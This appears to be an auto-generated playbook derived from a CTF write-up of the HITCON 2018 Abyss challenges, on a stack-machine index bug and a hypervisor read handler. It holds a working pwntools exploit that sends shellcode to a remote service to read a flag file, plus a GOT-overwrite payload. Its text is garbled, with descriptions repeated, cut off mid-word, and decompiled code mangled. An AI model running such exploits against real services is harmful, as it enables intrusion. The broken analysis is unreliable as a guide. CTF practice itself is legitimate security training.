# Abyss I II III

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6AD5F34321046AE5`
> Repository: yuawn/CTF
> Original path: 2018/HITCON_CTF/Abyss_I_II_III/README.md
> Source: https://github.com/yuawn/CTF/blob/21b4244cdae98033b943bbee8c69674510fa7a99/2018/HITCON_CTF/Abyss_I_II_III/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** 2018
**Difficulty:** 

## Description

NX disable. swap function doesn't check the index, and the machine == stack[-1].

## Concept

NX disable. swap function doesn't check the index, and the machine == stack[-1].

## Objective

Reproduce the documented solution for Abyss I II III and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Abyss I
- Abyss I (command 2)
- Abyss I (command 3)
- Abyss II

## Tools

python, pwntools

## Phases

### analysis: Abyss I

NX disable. swap function doesn't check the index, and the machine == stack[-1].

```c
void swap_()
{
  unsigned int tmp;

  tmp = stack[machine - 1];
  stack[machine - 1] = stack[machine - 2];
  stack[machine - 2] = tmp;
}
```

### analysis: Abyss I (command 2)

NX disable. swap function doesn't check the index, and the machine == stack[-1].

```python
p = '31' + 'a' + op['minus']         # -31
p += op['swap']                      # stack point to write.got
p += 'a' + op['store']               # store the high 4 byte
p += str( 2107662 + 70 ) + op['add'] # add offset -> write.got point to our input
p += 'a' + op['fetch']               # recover high 4 byte
p += op['write'],                    # write() to jmp to our shellcode
```

### analysis: Abyss I (command 3)

NX disable. swap function doesn't check the index, and the machine == stack[-1].

```python
#!/usr/bin/env python
from pwn import *

# <REDACTED_FLAG>
# <REDACTED_FLAG>

context.arch = 'amd64'
host , port = '{target_ip}' , 31733
y = remote( host , port )

kernel = open( './kernel.bin' ).read()

s = '31a-\\a:2107732+a;,' + '\x90' * 70
s += asm(
    shellcraft.pushstr( 'flag\x00' ) + 
    shellcraft.open( 'rsp' , 0 , 0 ) +
    shellcraft.read( 'rax' , 'rsp' , 0x70 ) +
    shellcraft.write( 1 , 'rsp' , 0x70 )
)

y.sendlineafter( 'down.' , s )

y.interactive()
```

### analysis: Abyss II

Part of code of hypercall read handler in Hypervisor: Kernel entry is 0, if we can let but == 0, so that we are able to overwrite the kernel memory. Hypervisor will get the return value of kmalloc(). Hypercall read handler: Kernel kmalloc(): len > 0xffffffff: if ( len > 0xFFFFFFFF ) return 0i64; if kmalloc doesnt find the appropriate chunk in sorted bin, it will allocate from top by malloc_top. ret = malloc_top(nb); if ( ret ) return ret; If malloc_top return 0, it won't return 0 directly, but k

```c
rw((unsigned int)fd_map[fd].real_fd, *(_QWORD *)&vm->mem + buf, len);
```

**Expected:** return value of kmalloc().

### analysis: Abyss II (command 2)

Part of code of hypercall read handler in Hypervisor: Kernel entry is 0, if we can let but == 0, so that we are able to overwrite the kernel memory. Hypervisor will get the return value of kmalloc(). Hypercall read handler: Kernel kmalloc(): len > 0xffffffff: if ( len > 0xFFFFFFFF ) return 0i64; if kmalloc doesnt find the appropriate chunk in sorted bin, it will allocate from top by malloc_top. ret = malloc_top(nb); if ( ret ) return ret; If malloc_top return 0, it won't return 0 directly, but k

```c
vaddr = *(_DWORD *)(vm->run + *(_QWORD *)(vm->run + 40LL));
if ( (unsigned __int64)vaddr >= vm->mem_size )
     __assert_fail("0 mem_size", "hypercall.c", 0x7Eu, "handle_rw");
arg = (_QWORD *)(*(_QWORD *)&vm->mem + vaddr);
fd = *arg;
buf = arg[1];
len = arg[2];
MAY_INIT_FD_MAP();
if ( fd >= 0 && fd = vm->mem_size )
        __assert_fail("0 mem_size", "hypercall.c", 0x83u, "handle_rw");
    read_ret = rw((unsigned int)fd_map[fd].real_fd, *(_QWORD *)&vm->mem + buf, len);
    if ( read_ret < 0 )
        read_ret = -*__errno_location();
}
else
{
    read_ret = -9;
}
```

**Expected:** return value of kmalloc().

### analysis: Abyss II (command 3)

Part of code of hypercall read handler in Hypervisor: Kernel entry is 0, if we can let but == 0, so that we are able to overwrite the kernel memory. Hypervisor will get the return value of kmalloc(). Hypercall read handler: Kernel kmalloc(): len > 0xffffffff: if ( len > 0xFFFFFFFF ) return 0i64; if kmalloc doesnt find the appropriate chunk in sorted bin, it will allocate from top by malloc_top. ret = malloc_top(nb); if ( ret ) return ret; If malloc_top return 0, it won't return 0 directly, but k

```c
signed __int64 __usercall sys_read@(__int64 size_@, int fd_@, unsigned __int64 buf@)
{
  signed __int64 ret; // rbx
  __int64 l; // r12
  void *vbuf; // rbp
  _QWORD *dst; // r13
  __int64 paddr; // rsi
  __int64 v8; // rcx

  ret = -9i64;
  if ( fd_ >= 0 )
  {
    l = size_;
    vbuf = (void *)buf;
    ret = -14i64;
    if ( (unsigned int)access_ok(size_, 1, buf) )
    {
      dst = (_QWORD *)kmalloc(l, 0);
      paddr = physical((signed __int64)dst);
      ret = (signed int)hyper_read(l, v8, fd_, paddr);
      if ( ret >= 0 )
        qmemcpy(vbuf, dst, ret);
      kfree(dst);
    }
  }
  return ret;
}

__int64 __usercall hyper_read@(__int64 len@, __int64 a2@, int fd@, __int64 buf@)
{
  __int64 l; // r12
  _QWORD *vaddr; // rax
  _QWORD *v; // rbx
  unsigned int paddr; // eax
  unsigned int v8; // ST0C_4

  l = len;
  vaddr = (_QWORD *)kmalloc(0x18ui64, 0);
  *vaddr = fd;
  vaddr[1] = buf;
  vaddr[2] = l;
  v = vaddr;
  paddr = physical((signed __int64)vaddr);
  vmmcall(0x8001u, paddr);
  kfree(v);
  return v8;
}
```

**Expected:** return value of kmalloc().

## Source

- Repository: `yuawn/CTF`
- Path: `2018/HITCON_CTF/Abyss_I_II_III/README.md`
- Commit: `21b4244cdae98033b943bbee8c69674510fa7a99`
- URL: https://github.com/yuawn/CTF/blob/21b4244cdae98033b943bbee8c69674510fa7a99/2018/HITCON_CTF/Abyss_I_II_III/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
